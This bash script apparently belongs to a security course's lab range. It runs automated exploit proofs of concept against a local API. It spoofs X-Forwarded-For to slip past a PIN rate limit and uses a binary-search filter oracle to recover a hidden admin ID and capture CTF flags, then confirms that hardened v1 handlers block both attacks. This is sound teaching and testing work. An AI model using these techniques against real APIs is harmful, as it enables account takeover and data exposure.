#!/usr/bin/env bash
set -e

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PORT=8628
BASE="http://127.0.0.1:${PORT}"

echo "════════════════════════════════════════════════════════════════"
echo " Chapter 28 API Recon & Abuse: Automated Exploit PoC"
echo " Target: ${BASE}"
echo "════════════════════════════════════════════════════════════════"

# 1. Start server in background if not already running
if ! curl -s "${BASE}/labs" >/dev/null 2>&1; then
    echo "[*] Starting local API Recon range server on ${BASE}..."
    go run "${DIR}/cmd/range" > /tmp/apirecon-range.log 2>&1 &
    RANGE_PID=$!
    trap "kill -9 ${RANGE_PID} 2>/dev/null || true" EXIT
    for i in {1..30}; do
        if curl -s "${BASE}/labs" >/dev/null 2>&1; then break; fi
        sleep 0.2
    done
fi

echo "[✓] Range server is running and responding."
curl -s -X POST "${BASE}/reset" >/dev/null

echo ""
echo "================================================================"
echo " CHALLENGE 1: Token Bucket Rate Limit Bypass (IP Header Spoofing)"
echo " Vulnerable Endpoint: POST /v0/api/recover/verify"
echo "================================================================"

echo "[1.1] Demonstrating standard rate limit lockout on single IP (198.51.100.1)..."
for i in {1..5}; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" -X POST "${BASE}/v0/api/recover/verify" \
        -H "Content-Type: application/json" \
        -H "X-Forwarded-For: 198.51.100.1" \
        -d "{\"pin\":\"00$i\"}")
    echo "  Attempt $i: HTTP Status $STATUS"
done

LOCKOUT_STATUS=$(curl -s -o /dev/null -w "%{http_code}" -X POST "${BASE}/v0/api/recover/verify" \
    -H "Content-Type: application/json" \
    -H "X-Forwarded-For: 198.51.100.1" \
    -d '{"pin":"742"}')
echo "  Attempt 6 (same IP, correct PIN): HTTP Status ${LOCKOUT_STATUS} (locked out with 429)"

if [ "$LOCKOUT_STATUS" -ne 429 ]; then
    echo "[-] Error: Expected HTTP 429 lockout on attempt 6"
    exit 1
fi

echo ""
echo "[1.2] Bypassing rate limit by spoofing client IP via X-Forwarded-For..."
echo "  Sending PIN '742' with spoofed header X-Forwarded-For: 198.51.100.2..."

EXPLOIT_RESP=$(curl -s -X POST "${BASE}/v0/api/recover/verify" \
    -H "Content-Type: application/json" \
    -H "X-Forwarded-For: 198.51.100.2" \
    -d '{"pin":"742"}')

echo "  Response received: ${EXPLOIT_RESP}"

FLAG_RL=$(echo "${EXPLOIT_RESP}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)
if [ -z "$FLAG_RL" ]; then
    echo "[-] Failed to extract Rate Limit flag"
    exit 1
fi

echo "[✓] Captured Flag 1: ${FLAG_RL}"
VERIFY_RL=$(curl -s -G "${BASE}/verify" --data-urlencode "flag=${FLAG_RL}")
echo "  Verification: ${VERIFY_RL}"

echo ""
echo "================================================================"
echo " CHALLENGE 2: Filter Comparison Binary Search Oracle"
echo " Vulnerable Endpoint: GET /v0/api/account/filter?id_gt={val}"
echo "================================================================"

echo "[2.1] Executing binary search oracle to discover secret admin ID..."
LOW=0
HIGH=9999
STEPS=0

while [ $LOW -le $HIGH ]; do
    STEPS=$((STEPS + 1))
    MID=$(( (LOW + HIGH) / 2 ))
    PROBE=$(printf "usr_sec_%04d" $MID)
    
    RESP=$(curl -s "${BASE}/v0/api/account/filter?id_gt=${PROBE}")
    MATCHED=$(echo "$RESP" | grep -o '"matched":true' || true)
    
    if [ -n "$MATCHED" ]; then
        echo "  Step ${STEPS}: probe > ${PROBE} -> TRUE (target is higher)"
        LOW=$((MID + 1))
    else
        echo "  Step ${STEPS}: probe > ${PROBE} -> FALSE (target is <= ${PROBE})"
        HIGH=$((MID - 1))
    fi
done

RESOLVED_ID=$(printf "usr_sec_%04d" $LOW)
echo "[✓] Binary search converged in ${STEPS} steps to secret ID: ${RESOLVED_ID}"

echo ""
echo "[2.2] Fetching resolved account record: GET /v0/api/account/filter?id=${RESOLVED_ID}..."
ACC_RESP=$(curl -s "${BASE}/v0/api/account/filter?id=${RESOLVED_ID}")
echo "  Account details: ${ACC_RESP}"

FLAG_ORACLE=$(echo "${ACC_RESP}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)
if [ -z "$FLAG_ORACLE" ]; then
    echo "[-] Failed to extract Oracle flag"
    exit 1
fi

echo "[✓] Captured Flag 2: ${FLAG_ORACLE}"
VERIFY_ORACLE=$(curl -s -G "${BASE}/verify" --data-urlencode "flag=${FLAG_ORACLE}")
echo "  Verification: ${VERIFY_ORACLE}"

echo ""
echo "================================================================"
echo " VERIFYING HARDENED DEFENSES (v1 Handlers)"
echo "================================================================"

echo "[3.1] Testing v1 rate limit defense against header spoofing..."
curl -s -X POST "${BASE}/reset" >/dev/null

for i in {1..5}; do
    curl -s -o /dev/null -X POST "${BASE}/v1/api/recover/verify" \
        -H "Content-Type: application/json" \
        -H "X-Forwarded-For: 203.0.113.$i" \
        -d "{\"pin\":\"00$i\"}"
done

# Attempt 6 with spoofed header must be rejected with 429
V1_RL_STATUS=$(curl -s -o /dev/null -w "%{http_code}" -X POST "${BASE}/v1/api/recover/verify" \
    -H "Content-Type: application/json" \
    -H "X-Forwarded-For: 203.0.113.99" \
    -d '{"pin":"742"}')
echo "  v1 status with spoofed header after 5 attempts: ${V1_RL_STATUS} (expected 429 Too Many Requests)"

if [ "$V1_RL_STATUS" -ne 429 ]; then
    echo "[-] Defense failed: v1 accepted request despite 5 attempts from client!"
    exit 1
fi
echo "[✓] Defense verified: v1 strictly enforces RemoteAddr rate limits and ignores client headers."

echo ""
echo "[3.2] Testing v1 filter defense against inequality range operators..."
V1_FILTER_RESP=$(curl -s -i "${BASE}/v1/api/account/filter?id_gt=usr_sec_5000")
V1_FILTER_STATUS=$(echo "${V1_FILTER_RESP}" | head -n 1 | awk '{print $2}')
echo "  v1 response status on ?id_gt= query: ${V1_FILTER_STATUS} (expected 400 Bad Request)"
echo "  v1 response body:"
echo "${V1_FILTER_RESP}" | sed '1,/^\r\{0,1\}$/d'

if [ "$V1_FILTER_STATUS" -ne 400 ]; then
    echo "[-] Defense failed: v1 did not reject ?id_gt= query with 400!"
    exit 1
fi
echo "[✓] Defense verified: v1 successfully blocks range operators on identity fields."

echo ""
echo "════════════════════════════════════════════════════════════════"
echo " All Chapter 28 API Recon & Abuse tests and exploits PASSED!"
echo "════════════════════════════════════════════════════════════════"
exit 0
